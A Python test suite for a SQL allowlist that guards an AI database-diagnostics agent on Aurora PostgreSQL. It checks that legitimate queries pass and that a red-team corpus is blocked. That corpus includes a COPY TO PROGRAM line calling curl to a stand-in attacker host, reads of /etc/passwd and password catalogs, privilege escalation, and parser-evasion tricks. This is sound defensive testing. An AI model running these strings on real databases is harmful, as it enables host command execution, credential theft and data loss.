"""Adversarial test suite for the default-deny SQL allowlist.

This is the proof that the allowlist actually holds: a corpus of legitimate
diagnostic statements that MUST pass, and a red-team corpus of bypass attempts
that MUST ALL be blocked. Run with ``pytest`` from the ``mcp-server`` directory.
"""

import importlib.metadata
import inspect
import re

import pgparse
import pytest
from aurora_pg_guardrails import allowlist, block_reason, is_allowed
from aurora_pg_guardrails.allowlist import parse_sql, read_only_block_reason
from aurora_pg_guardrails.executor import (
    GuardedExecutor,
    ReadOnlyExecutor,
    RecordingExecutor,
    SqlBlockedError,
)
from workshop_repository import require_workshop_repository


def _blocked(sql: str) -> bool:
    return not is_allowed(sql)


# ---------------------------------------------------------------------------
# Permitted shapes — legitimate diagnostics must NOT be over-blocked
# ---------------------------------------------------------------------------


class TestPermittedShapes:
    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT pid FROM pg_stat_activity WHERE state = 'idle' LIMIT 20",
            "SELECT count(*) AS cnt FROM pg_stat_user_tables WHERE n_dead_tup > 10000",
            "SELECT datname, age(datfrozenxid) FROM pg_database WHERE datistemplate = false",
            "SELECT name, setting FROM pg_settings WHERE name LIKE 'autovacuum%'",
            "SELECT 1",
            "SELECT version()",
            "SELECT pg_backend_pid()",
            "SELECT current_setting('max_connections')",
            "WITH r AS (SELECT 1) SELECT * FROM r",
            "SHOW max_connections",
            "SHOW server_version",
            "SET application_name = 'dba_agent'",
            "SET statement_timeout = '300s'",
            "SET lock_timeout = '30s'",
            "SET idle_in_transaction_session_timeout = '60s'",
            "EXPLAIN SELECT * FROM orders WHERE id = 1",
            "EXPLAIN ANALYZE SELECT * FROM orders WHERE id = 1",
            "VACUUM ANALYZE orders",
            "VACUUM FREEZE orders",
            "ANALYZE orders",
            "CREATE INDEX CONCURRENTLY IF NOT EXISTS idx_o ON orders USING btree (customer_id)",
            "CREATE UNIQUE INDEX CONCURRENTLY idx_u ON orders (id)",
            "REINDEX INDEX CONCURRENTLY idx_o",
        ],
    )
    def test_permitted_shapes_allowed(self, sql):
        assert _blocked(sql) is False, f"over-blocked legitimate SQL: {sql}"

    def test_empty_sql_not_blocked(self):
        # Empty SQL passes — usually a non-SQL action.
        assert _blocked("") is False

    def test_allowed_returns_none_reason(self):
        assert block_reason("SELECT 1") is None


# ---------------------------------------------------------------------------
# Forbidden statement types
# ---------------------------------------------------------------------------


class TestForbiddenStatements:
    @pytest.mark.parametrize(
        "sql",
        [
            "DROP TABLE orders",
            "DROP DATABASE mydb",
            "drop database mydb",
            "DROP SCHEMA public CASCADE",
            "DROP SCHEMA app",  # bare DROP SCHEMA (old regex required CASCADE)
            "TRUNCATE TABLE orders",
            "TRUNCATE orders",
            "ALTER SYSTEM SET work_mem = '64MB'",
            "drop\n  DATABASE mydb",
            "alter   system set x = 1",
        ],
    )
    def test_forbidden_statements_blocked(self, sql):
        assert _blocked(sql) is True, f"escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            "DELETE FROM orders;",
            "DELETE FROM orders WHERE id = 1",
            "DELETE FROM public.orders AS o",
            "UPDATE orders SET status = 'x'",
            "UPDATE orders SET status = 'x' WHERE id = 1",
            "INSERT INTO orders (id) VALUES (1)",
        ],
    )
    def test_all_dml_blocked(self, sql):
        # Under the allowlist the agent's execution path never issues row DML —
        # so ALL DML is blocked, with or without a WHERE clause.
        assert _blocked(sql) is True, f"DML escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            "CREATE SUBSCRIPTION sub CONNECTION 'host=x' PUBLICATION p",
            "CREATE PUBLICATION pub FOR ALL TABLES",
            "CREATE TABLE leak AS SELECT * FROM pg_shadow",
        ],
    )
    def test_forbidden_create_shapes_blocked(self, sql):
        assert _blocked(sql) is True, f"escaped: {sql}"


# ---------------------------------------------------------------------------
# Statement batching
# ---------------------------------------------------------------------------


class TestBatching:
    def test_multiple_statements_blocked(self):
        reason = block_reason("SELECT 1; SELECT 2;")
        assert reason is not None
        assert "batching" in reason.lower()

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT 1; DROP TRIGGER audit ON orders;",
            "DELETE FROM orders WHERE id=1; DROP TABLE shadow;",
            "SELECT 1;;; DROP VIEW v",
            "SELECT version(); SELECT current_user; DROP SEQUENCE s CASCADE",
        ],
    )
    def test_benign_leader_smuggle_blocked(self, sql):
        assert _blocked(sql) is True, f"smuggle escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT 'a\\'; DELETE FROM orders; SELECT 'b'",
            "SELECT 'a\\'; DROP TABLE orders; SELECT 'b'",
            "SELECT 'a\\'; VACUUM orders; SELECT 'b'",
            "SELECT 'a\\'; SELECT 2; SELECT 'b'",
        ],
    )
    def test_a_backslash_before_a_quote_hides_no_statement(self, sql):
        """sqlparse reads a backslash before a quote as an escape, so these are one string to
        it. PostgreSQL ends the string at that quote and runs three statements."""
        assert len(parse_sql(sql)) == 3
        reason = block_reason(sql)
        assert reason is not None
        assert "batching" in reason.lower()

    def test_a_semicolon_inside_a_string_is_not_a_batch(self):
        assert _blocked("SELECT 'it''s; fine'") is False


# ---------------------------------------------------------------------------
# pg_terminate_backend — allowed only when identity and transaction are re-asserted
# ---------------------------------------------------------------------------


class TestTerminateBackend:
    def test_literal_pid_is_blocked(self):
        assert _blocked("SELECT pg_terminate_backend(1234)") is True

    def test_checkout_identity_and_transaction_bound_shape_is_allowed(self):
        sql = (
            "SELECT pg_terminate_backend(pid) FROM pg_stat_activity "
            "WHERE pid = 1234 "
            "AND application_name = 'checkout:checkout-2026.08.3:req-a' "
            "AND usename = 'agenteats_checkout' "
            "AND state = 'idle in transaction' "
            "AND wait_event_type = 'Client' "
            "AND wait_event = 'ClientRead' "
            "AND backend_start = TIMESTAMPTZ '2026-08-28 09:00:00+00' "
            "AND xact_start = TIMESTAMPTZ '2026-08-28 09:59:00+00' "
            "AND backend_xid::text = '42' "
            "AND state_change = TIMESTAMPTZ '2026-08-28 10:00:00+00'"
        )
        assert _blocked(sql) is False

    @pytest.mark.parametrize(
        ("state", "wait_type", "wait_event"),
        [
            ("active", "Client", "ClientWrite"),
            ("active", "Client", "ClientRead"),
            ("idle in transaction", "Client", "ClientWrite"),
            ("idle in transaction", "Lock", "transactionid"),
        ],
    )
    def test_checkout_identity_shape_rejects_every_unsafe_state_or_wait(
        self, state, wait_type, wait_event
    ):
        sql = (
            "SELECT pg_terminate_backend(pid) FROM pg_stat_activity "
            "WHERE pid = 1234 "
            "AND application_name = 'checkout:checkout-2026.08.3:req-a' "
            "AND usename = 'agenteats_checkout' "
            f"AND state = '{state}' "
            f"AND wait_event_type = '{wait_type}' "
            f"AND wait_event = '{wait_event}' "
            "AND backend_start = TIMESTAMPTZ '2026-08-28 09:00:00+00' "
            "AND xact_start = TIMESTAMPTZ '2026-08-28 09:59:00+00' "
            "AND backend_xid::text = '42' "
            "AND state_change = TIMESTAMPTZ '2026-08-28 10:00:00+00'"
        )
        assert _blocked(sql) is True

    def test_checkout_identity_shape_without_transaction_incarnation_is_blocked(self):
        sql = (
            "SELECT pg_terminate_backend(pid) FROM pg_stat_activity "
            "WHERE pid = 1234 "
            "AND application_name = 'checkout:checkout-2026.08.3:req-a' "
            "AND usename = 'agenteats_checkout' "
            "AND state = 'idle in transaction' "
            "AND wait_event_type = 'Client' "
            "AND wait_event = 'ClientRead'"
        )
        assert _blocked(sql) is True

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT pg_terminate_backend(pid) FROM pg_stat_activity WHERE state = 'idle'",
            "SELECT pg_terminate_backend(pid) FROM pg_stat_activity",
            "SELECT pg_terminate_backend((SELECT pid FROM pg_stat_activity LIMIT 1))",
        ],
    )
    def test_mass_or_subquery_terminate_blocked(self, sql):
        assert _blocked(sql) is True, f"mass-kill escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT pg_terminate_backend(1234), pg_terminate_backend(5678)",
            "SELECT pg_terminate_backend(1234) UNION SELECT pg_terminate_backend(5678)",
            "SELECT CASE WHEN true THEN pg_terminate_backend(1234) END",
        ],
    )
    def test_multiple_or_wrapped_literal_terminations_blocked(self, sql):
        assert _blocked(sql) is True, f"non-exact terminate escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            # Quoting the name puts a `"` between it and the parenthesis a text
            # pattern anchors on, while PostgreSQL resolves it to the same function.
            'SELECT "pg_terminate_backend"(pid) FROM pg_stat_activity',
            'SELECT pg_catalog."pg_terminate_backend"(pid) FROM pg_stat_activity',
            'SELECT "PG_TERMINATE_BACKEND"(1234)',
            # A Unicode-escaped identifier never contains the function name as text.
            'SELECT U&"pg\\005fterminate_backend"(pid) FROM pg_stat_activity',
            'SELECT U&"pg\\005fterminate\\005fbackend"(1234)',
            'SELECT "pg_terminate_backend" (pid) FROM pg_stat_activity WHERE pid = 1',
            'SELECT count(*) FROM (SELECT "pg_terminate_backend"(pid) FROM pg_stat_activity) t',
        ],
    )
    def test_terminate_spelled_as_a_quoted_or_escaped_identifier_is_blocked(self, sql):
        reason = block_reason(sql)
        assert reason is not None, f"quoted-identifier terminate escaped: {sql}"
        assert "identity-bound template" in reason or "safety parser" in reason

    def test_the_identity_template_still_passes_after_parser_based_detection(self):
        sql = (
            "SELECT pg_terminate_backend(pid) FROM pg_stat_activity "
            "WHERE pid = 1234 "
            "AND application_name = 'checkout:checkout-2026.08.3:req-a' "
            "AND usename = 'agenteats_checkout' "
            "AND state = 'idle in transaction' "
            "AND wait_event_type = 'Client' "
            "AND wait_event = 'ClientRead' "
            "AND backend_start = TIMESTAMPTZ '2026-08-28 09:00:00+00' "
            "AND xact_start = TIMESTAMPTZ '2026-08-28 09:59:00+00' "
            "AND backend_xid::text = '42' "
            "AND state_change = TIMESTAMPTZ '2026-08-28 10:00:00+00'"
        )
        assert block_reason(sql) is None


class TestRowLockingReads:
    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM orders FOR UPDATE",
            "SELECT * FROM orders FOR NO KEY UPDATE",
            "SELECT * FROM orders FOR SHARE",
            "SELECT * FROM orders FOR KEY SHARE",
            "SELECT * FROM orders FOR UPDATE NOWAIT",
            "SELECT * FROM orders FOR UPDATE SKIP LOCKED",
            "SELECT * FROM orders FOR SHARE OF orders",
            "WITH held AS (SELECT id FROM orders FOR SHARE) SELECT count(*) FROM held",
            "SELECT (SELECT 1 FROM orders FOR KEY SHARE LIMIT 1)",
            "EXPLAIN SELECT * FROM orders FOR SHARE",
            "SELECT * FROM orders /* FOR */ FOR SHARE",
        ],
    )
    def test_row_locking_reads_are_blocked_with_their_own_reason(self, sql):
        reason = block_reason(sql)
        assert reason is not None, f"row-locking read escaped: {sql}"
        assert "Row-locking reads" in reason, reason

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM orders WHERE note = 'FOR SHARE'",
            "SELECT * FROM orders WHERE note = 'for update'",
            "SELECT id FROM orders WHERE customer_id = 1 ORDER BY id FOR_SHARE_LIMIT",
        ],
    )
    def test_locking_words_inside_literals_are_not_over_blocked(self, sql):
        reason = block_reason(sql)
        assert reason is None or "Row-locking reads" not in reason, reason


class TestTimeoutCeiling:
    @pytest.mark.parametrize(
        "sql",
        [
            "SET statement_timeout = '300s'",
            "SET statement_timeout = '5min'",
            "SET statement_timeout = 300000",
            "SET statement_timeout = '299999ms'",
            "SET lock_timeout = '30s'",
            "SET idle_in_transaction_session_timeout = '60s'",
            "SET statement_timeout TO '120s'",
        ],
    )
    def test_timeouts_at_or_below_the_executor_bound_are_allowed(self, sql):
        assert block_reason(sql) is None

    @pytest.mark.parametrize(
        "sql",
        [
            "SET statement_timeout = '301s'",
            "SET statement_timeout = '999999999s'",
            "SET statement_timeout = '6min'",
            "SET statement_timeout = '1h'",
            "SET statement_timeout = '1d'",
            "SET statement_timeout = 300001",
            "SET lock_timeout TO '10min'",
            "SET idle_in_transaction_session_timeout = '2h'",
        ],
    )
    def test_timeouts_above_the_executor_bound_are_blocked(self, sql):
        reason = block_reason(sql)
        assert reason is not None, f"oversized timeout escaped: {sql}"
        assert "above 300s" in reason, reason


# ---------------------------------------------------------------------------
# Red-team bypass corpus — every string here MUST be blocked
# ---------------------------------------------------------------------------


class TestBypassVectors:
    # ── TRUNCATE: the "APPROVED" sentinel is attacker-appendable ──────
    def test_truncate_with_approved_sentinel_blocked(self):
        assert _blocked("TRUNCATE orders; -- APPROVED") is True

    # ── DO blocks: arbitrary PL/pgSQL wrapping forbidden statements ───
    @pytest.mark.parametrize(
        "sql",
        [
            "DO $$ BEGIN EXECUTE 'DROP TABLE orders'; END $$;",
            "DO 'BEGIN PERFORM 1; END' LANGUAGE plpgsql",
            "DO$x$ BEGIN DROP TABLE orders; END $x$",
        ],
    )
    def test_do_blocks_blocked(self, sql):
        assert _blocked(sql) is True, f"DO block escaped: {sql}"

    # ── COPY ... PROGRAM: shell execution on the host ────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "COPY orders TO PROGRAM 'curl http://evil.example/$(whoami)'",
            "COPY orders FROM PROGRAM 'sh -c id'",
            "COPY orders TO STDOUT",
        ],
    )
    def test_copy_blocked(self, sql):
        assert _blocked(sql) is True, f"COPY escaped: {sql}"

    # ── Privilege changes ─────────────────────────────────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "GRANT ALL ON orders TO public",
            "GRANT pg_read_server_files TO app_user",
            "REVOKE SELECT ON orders FROM analyst",
            "ALTER ROLE app_user SUPERUSER",
            "CREATE ROLE evil LOGIN SUPERUSER PASSWORD 'x'",
            "DROP ROLE app_user",
            "ALTER USER app_user PASSWORD 'newpw'",
        ],
    )
    def test_privilege_changes_blocked(self, sql):
        assert _blocked(sql) is True, f"privilege change escaped: {sql}"

    # ── Extension management ──────────────────────────────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "CREATE EXTENSION pg_cron",
            "DROP EXTENSION pgcrypto",
        ],
    )
    def test_extension_management_blocked(self, sql):
        assert _blocked(sql) is True, f"extension mgmt escaped: {sql}"

    # ── session_replication_role / trigger disabling ─────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "SET session_replication_role = replica",
            "ALTER TABLE orders DISABLE TRIGGER ALL",
        ],
    )
    def test_integrity_bypass_blocked(self, sql):
        assert _blocked(sql) is True, f"integrity bypass escaped: {sql}"

    # ── CREATE/ALTER FUNCTION|PROCEDURE (body wraps forbidden stmts) ──
    @pytest.mark.parametrize(
        "sql",
        [
            "CREATE FUNCTION evil() RETURNS void AS $$ BEGIN DROP TABLE orders; END $$ LANGUAGE plpgsql",
            "CREATE OR REPLACE FUNCTION f() RETURNS int AS $$ SELECT 1 $$ LANGUAGE sql SECURITY DEFINER",
            "CREATE PROCEDURE p() AS $$ BEGIN PERFORM 1; END $$ LANGUAGE plpgsql",
            "ALTER FUNCTION f() OWNER TO postgres",
        ],
    )
    def test_function_creation_blocked(self, sql):
        assert _blocked(sql) is True, f"function creation escaped: {sql}"

    # ── Dangerous server-side functions inside a SELECT ──────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT pg_read_file('/etc/passwd')",
            "SELECT pg_read_binary_file('/etc/passwd')",
            "SELECT pg_ls_dir('/')",
            "SELECT lo_export(1234, '/tmp/x')",
            "SELECT lo_put(1234, 0, 'data')",
            "SELECT lo_from_bytea(0, 'data')",
            "SELECT dblink_exec('dbname=x', 'DROP TABLE y')",
            "SELECT pg_background_launch('DROP TABLE z')",
            "SELECT set_config('rds.force_ssl', '0', false)",
            "SELECT pg_sleep(10)",
            "SELECT pg_advisory_lock(1)",
            "SELECT pg_stat_statements_reset()",
            "SELECT pg_cancel_backend(1234)",
        ],
    )
    def test_dangerous_functions_blocked(self, sql):
        assert _blocked(sql) is True, f"dangerous fn escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT nextval('workshop_seq')",
            "SELECT setval('workshop_seq', 1)",
            "SELECT pg_notify('workshop', 'changed')",
            "SELECT lo_create(12345)",
            "SELECT participant_owned_function()",
            "SELECT public.participant_owned_function()",
            "SELECT \"nextval\"('workshop_seq')",
            'SELECT "public"."count"(*)',
        ],
    )
    def test_unapproved_select_functions_blocked(self, sql):
        assert _blocked(sql) is True, f"unapproved SELECT function escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT pg_catalog.count(*) FROM pg_stat_activity",
            "SELECT pg_catalog.current_setting('statement_timeout')",
        ],
    )
    def test_explicit_pg_catalog_diagnostic_functions_allowed(self, sql):
        assert _blocked(sql) is False, f"pg_catalog diagnostic function blocked: {sql}"

    # ── Credential-catalog / sensitive-config disclosure ─────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM pg_authid",
            "SELECT rolname, rolpassword FROM pg_authid",
            "SELECT * FROM pg_shadow",
            "SELECT umoptions FROM pg_user_mapping",
            "SHOW ALL",
            "SHOW archive_command",
            "SELECT current_setting('ssl_key_file')",
        ],
    )
    def test_credential_and_config_disclosure_blocked(self, sql):
        assert _blocked(sql) is True, f"disclosure escaped: {sql}"

    # ── Direct system-catalog table writes ───────────────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "UPDATE pg_authid SET rolsuper = true WHERE rolname = 'app'",
            "UPDATE pg_proc SET prosrc = 'evil' WHERE proname = 'f'",
            "UPDATE pg_class SET relrowsecurity = false",
            "INSERT INTO pg_auth_members VALUES (1, 2, 3, false)",
            "UPDATE pg_shadow SET passwd = 'x'",
        ],
    )
    def test_catalog_writes_blocked(self, sql):
        assert _blocked(sql) is True, f"catalog write escaped: {sql}"

    # ── Object DROPs that aren't DROP INDEX ──────────────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "DROP FUNCTION f()",
            "DROP TRIGGER audit ON orders",
            "DROP VIEW v",
            "DROP SEQUENCE s",
            "DROP POLICY p ON orders",
            "DROP MATERIALIZED VIEW mv",
        ],
    )
    def test_object_drops_blocked(self, sql):
        assert _blocked(sql) is True, f"object drop escaped: {sql}"

    # ── Persistent malicious objects ─────────────────────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "CREATE TRIGGER t AFTER INSERT ON orders EXECUTE FUNCTION f()",
            "CREATE RULE r AS ON DELETE TO orders DO INSTEAD NOTHING",
        ],
    )
    def test_persistent_objects_blocked(self, sql):
        assert _blocked(sql) is True, f"persistent object escaped: {sql}"

    # ── SET tampering beyond the four hygiene params ─────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "SET search_path = evil, public",
            "SET ROLE postgres",
            "SET SESSION AUTHORIZATION postgres",
            "RESET search_path",
            "SET statement_timeout = 0",
            "SET application_name = (SELECT passwd FROM pg_shadow)",
        ],
    )
    def test_set_tampering_blocked(self, sql):
        assert _blocked(sql) is True, f"SET tampering escaped: {sql}"

    # ── PostgreSQL nests block comments; sqlparse and the regexes do not ──
    @pytest.mark.parametrize(
        ("sql", "reason"),
        [
            ("VACUUM /*/**/ orders --*/ FULL orders", "VACUUM FULL"),
            ("REINDEX /*/**/ INDEX i --*/ SCHEMA CONCURRENTLY public", "Only REINDEX INDEX"),
            ("REINDEX /*/**/ INDEX i --*/ DATABASE CONCURRENTLY app", "Only REINDEX INDEX"),
            ("CREATE INDEX /*/**/ i ON t (a) --*/ j ON t ((length(a)))", "expression indexes"),
            ("CREATE INDEX /*/**/ i ON t (a) --*/ j ON t (a) WHERE a <> ''", "Partial indexes"),
            ("SET /*/**/ application_name = x --*/ ROLE other_role", "SET role"),
            ("SET /*/**/ application_name = x --*/ search_path = evil", "SET search_path"),
            ("SET /*/**/ statement_timeout = 5 --*/ lock_timeout = 0", "disables the timeout"),
            ("SET statement_timeout = '0h'", "whole duration"),
            ("SET statement_timeout = '400us'", "whole duration"),
            ("SET statement_timeout = '1.5h'", "whole duration"),
        ],
    )
    def test_a_rule_reads_what_postgresql_runs(self, sql, reason):
        assert reason in (block_reason(sql) or "allowed")

    @pytest.mark.parametrize(
        "sql",
        [
            "VACUUM /* nightly */ (ANALYZE) orders",
            "REINDEX /* bloat */ INDEX CONCURRENTLY orders_idx",
            "CREATE UNIQUE INDEX /* new */ CONCURRENTLY i ON orders (a, b DESC) INCLUDE (c)",
            "SET /* bound it */ statement_timeout = '5 s'",
            "RESET application_name",
        ],
    )
    def test_an_ordinary_comment_changes_nothing(self, sql):
        assert block_reason(sql) is None

    @pytest.mark.parametrize("call", ["trim(query)", "trim(LEADING FROM query)", "rtrim(query)"])
    def test_trim_is_a_permitted_read_function(self, call):
        assert block_reason(f"SELECT {call} FROM pg_stat_activity") is None

    # ── REINDEX SYSTEM/DATABASE (catalog-wide locks) ─────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "REINDEX SYSTEM mydb",
            "REINDEX DATABASE mydb",
        ],
    )
    def test_reindex_catalog_blocked(self, sql):
        assert _blocked(sql) is True, f"REINDEX escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            "VACUUM FULL orders",
            "VACUUM (FULL, ANALYZE) orders",
        ],
    )
    def test_vacuum_full_blocked(self, sql):
        assert _blocked(sql) is True, f"VACUUM FULL escaped: {sql}"

    # ── EXPLAIN ANALYZE actually EXECUTES — never on a mutation ──────
    @pytest.mark.parametrize(
        "sql",
        [
            "EXPLAIN ANALYZE UPDATE orders SET x = 1",
            "EXPLAIN (ANALYZE, BUFFERS) DELETE FROM orders",
        ],
    )
    def test_explain_analyze_mutation_blocked(self, sql):
        assert _blocked(sql) is True, f"EXPLAIN ANALYZE mutation escaped: {sql}"

    @pytest.mark.parametrize(
        "sql",
        [
            "EXPLAIN ANALYZE SELECT nextval('workshop_seq')",
            "EXPLAIN (ANALYZE, BUFFERS) SELECT participant_owned_function()",
        ],
    )
    def test_explain_analyze_unapproved_function_blocked(self, sql):
        assert _blocked(sql) is True, f"EXPLAIN function execution escaped: {sql}"

    # ── Comment-split keyword evasion ────────────────────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "ALTER/**/TABLE orders DISABLE TRIGGER ALL",
            "DR/**/OP TABLE orders",
        ],
    )
    def test_comment_split_evasion_blocked(self, sql):
        assert _blocked(sql) is True, f"comment-split escaped: {sql}"

    # ── Data-modifying / disguised CTEs ──────────────────────────────
    @pytest.mark.parametrize(
        "sql",
        [
            "WITH d AS (DELETE FROM orders RETURNING *) SELECT * FROM d",
            "WITH data AS (SELECT * FROM users) COPY (SELECT * FROM data) TO STDOUT",
        ],
    )
    def test_disguised_cte_blocked(self, sql):
        assert _blocked(sql) is True, f"disguised CTE escaped: {sql}"

    # ── Functional/expression indexes (build-time code execution) ────
    @pytest.mark.parametrize(
        "sql",
        [
            "CREATE INDEX idx_evil ON orders ((SELECT 1))",
            "CREATE INDEX idx_fn ON orders (lower(email))",
        ],
    )
    def test_expression_indexes_blocked(self, sql):
        assert _blocked(sql) is True, f"expression index escaped: {sql}"

    def test_partial_index_predicate_blocked(self):
        sql = "CREATE INDEX idx_partial ON orders (id) WHERE public.side_effect(id)"
        assert _blocked(sql) is True

    # ── SELECT ... INTO: DDL wearing a read verb ─────────────────────
    # sqlparse types the head as Keyword.DML SELECT, so this reaches the
    # read branch of the allowlist. It creates a relation.
    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * INTO newtab FROM orders",
            "SELECT id, total INTO TABLE newtab FROM orders",
            "SELECT * INTO TEMP newtab FROM orders",
            "SELECT * INTO TEMPORARY newtab FROM orders",
            "SELECT * INTO UNLOGGED newtab FROM orders",
            "WITH c AS (SELECT 1) SELECT * INTO newtab FROM c",
            "select * into newtab from orders",
            "SELECT/**/*/**/INTO newtab FROM orders",
        ],
    )
    def test_select_into_blocked(self, sql):
        assert _blocked(sql) is True, f"SELECT INTO escaped: {sql}"

    # ── query_to_xml family: executes an arbitrary query string ──────
    # Unlike table_to_xml (relation name, caught by the catalog rules),
    # these take SQL as a string literal the parser never inspects.
    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT query_to_xml('SELECT rolpassword FROM pg_authid', false, false, '')",
            "SELECT query_to_xmlschema('SELECT 1', false, false, '')",
            "SELECT query_to_xml_and_xmlschema('SELECT 1', false, false, '')",
            "SELECT QUERY_TO_XML ('SELECT 1', false, false, '')",
            "SELECT pg_catalog.query_to_xml('SELECT 1', false, false, '')",
        ],
    )
    def test_query_to_xml_blocked(self, sql):
        assert _blocked(sql) is True, f"query_to_xml escaped: {sql}"

    # ── || concatenation splitting a denylisted string literal ───────
    # A rule that keys on a literal value must still fire when the
    # literal was assembled from adjacent pieces.
    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT current_setting('data_' || 'directory')",
            "SELECT current_setting('data_'||'directory')",
            "SELECT current_setting('ssl_' || 'key_file')",
            "SELECT set_config('rds.force_' || 'ssl', '0', false)",
        ],
    )
    def test_concatenated_literal_evasion_blocked(self, sql):
        assert _blocked(sql) is True, f"concat evasion escaped: {sql}"


class TestNoOverBlocking:
    """The three bypass fixes must not reject legitimate read shapes.

    ``_select_into_block_reason`` runs on every statement with a read head and
    ``_concat_folded_variant`` adds a variant every denylist rule is matched
    against, so both are positioned to cause false positives.
    """

    @pytest.mark.parametrize(
        "sql",
        [
            "SELECT * FROM pg_stat_activity",
            "SELECT n_dead_tup FROM pg_stat_user_tables WHERE relname = 'orders'",
            "SELECT current_setting('statement_timeout')",
            "SELECT 'part_' || 'one' AS label FROM orders",
            "SELECT relname FROM pg_class WHERE relname LIKE 'into%'",
            "EXPLAIN (ANALYZE, FORMAT JSON) SELECT * FROM orders WHERE id = 1 LIMIT 10",
            "WITH c AS (SELECT 1 AS x) SELECT * FROM c",
            "SHOW statement_timeout",
        ],
    )
    def test_legitimate_reads_still_allowed(self, sql):
        assert _blocked(sql) is False, f"false positive on: {sql}"

    def test_insert_into_reports_insert_not_into(self):
        """``INSERT INTO`` must not be misattributed to the SELECT INTO rule."""
        reason = block_reason("INSERT INTO orders VALUES (1)")
        assert reason is not None
        assert "INSERT" in reason
        assert "SELECT ... INTO" not in reason


class TestDropIndexIsRefusedAndTheContractSaysSo:
    """The workshop advertises a reversible index fix. It must not imply the agent
    can execute the reversal, because the allowlist refuses every DROP."""

    def test_drop_index_concurrently_is_refused(self):
        # Must fail if DROP INDEX is ever allowlisted. A comment in allowlist.py
        # once claimed "DROP INDEX is gated by the allowlist", implying it was
        # permitted; it is not, and create_index's rollback_command is therefore an
        # operator action. If this starts passing, that contract changed silently.
        assert block_reason("DROP INDEX CONCURRENTLY IF EXISTS public.idx_orders_customer")
        assert block_reason("DROP INDEX public.idx_orders_customer")

    def test_create_index_marks_its_rollback_as_operator_only(self):
        # Must fail if create_index advertises a rollback the agent could run:
        # a skill reading `rollback_executable_by_agent` must be able to tell the
        # difference between "here is how to undo this" and "I can undo this".
        from aurora_pg_guardrails import tools

        source = inspect.getsource(tools.create_index)
        assert "rollback_executable_by_agent" in source


# ---------------------------------------------------------------------------
# The two functions the Super Bowl mechanisms need
# ---------------------------------------------------------------------------


def test_cardinality_is_permitted_because_the_root_blocker_needs_it() -> None:
    """``cardinality(pg_blocking_pids(pid))`` is how "waiting on anything" is asked.

    That question is the root-blocker derivation: the session at the head of a queue is the
    one waiting on nothing. Without this the hot-row lane cannot be diagnosed at all.
    """
    assert (
        block_reason("SELECT cardinality(pg_blocking_pids(pid)) AS n FROM pg_stat_activity") is None
    )


def test_aurora_replica_status_is_permitted_because_nothing_else_reports_reader_lag() -> None:
    """``pg_stat_replication`` is empty on Aurora whether or not a reader exists.

    Replicas read the same storage volume rather than a WAL stream, so Aurora's own view is
    the only place reader lag appears.
    """
    assert block_reason("SELECT * FROM aurora_replica_status()") is None


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT pg_snapshot_xmin(pg_current_snapshot()) AS oldest",
        "SELECT pg_snapshot_xmax(pg_current_snapshot()) AS next",
        "SELECT txid_current_if_assigned()",
        "SELECT pg_current_xact_id_if_assigned()",
        "SELECT has_table_privilege('weekend.user_sessions', 'SELECT')",
    ],
)
def test_the_horizon_questions_are_permitted(sql: str) -> None:
    """The Super Bowl horizon is diagnosed by asking which transaction every snapshot still
    needs; a pinned VACUUM cannot be explained without these read-only functions."""
    assert block_reason(sql) is None


def test_a_row_may_be_read_as_json_text() -> None:
    """The diagnostics Lambda's text retry wraps a SELECT in to_jsonb; the guard must admit it."""
    assert (
        block_reason(
            "SELECT to_jsonb(q.*)::text FROM (\nSELECT now() - xact_start AS age "
            "FROM pg_stat_activity\n) AS q"
        )
        is None
    )


@pytest.mark.parametrize(
    "sql",
    ["SELECT txid_current()", "SELECT pg_current_xact_id()"],
)
def test_functions_that_assign_a_transaction_id_stay_refused(sql: str) -> None:
    """Assigning an ID is a write; only the ``_if_assigned`` forms read without one."""
    reason = block_reason(sql)
    assert reason is not None and "not on the diagnostic function allowlist" in reason


@pytest.mark.parametrize(
    "sql",
    [
        "SELECT cardinality(ARRAY[1,2]); DROP TABLE orders",
        "SELECT aurora_replica_status(); DELETE FROM orders",
        "SELECT pg_snapshot_xmin(pg_current_snapshot()); DELETE FROM orders",
    ],
)
def test_the_new_functions_do_not_open_a_batching_hole(sql: str) -> None:
    """Adding a function to the read allowlist must not make a second statement reachable."""
    reason = block_reason(sql)
    assert reason is not None
    assert "multiple statements" in reason


@pytest.mark.parametrize(
    "sql",
    [
        "DROP TABLE agenteats.orders",
        "UPDATE agenteats.orders SET state = 'x'",
        "SELECT pg_read_file('/etc/passwd')",
        "TRUNCATE agenteats.orders",
    ],
)
def test_the_chokepoint_still_refuses_what_it_always_refused(sql: str) -> None:
    """The restore half. Widening the read-function set must not widen anything else."""
    assert block_reason(sql) is not None


def test_pg_is_in_recovery_is_permitted_so_a_reader_probe_can_prove_its_endpoint() -> None:
    """A "reader" connection that silently landed on the writer is the worst failure available.

    The writer always sees its own commits, so such a probe reports no divergence forever and
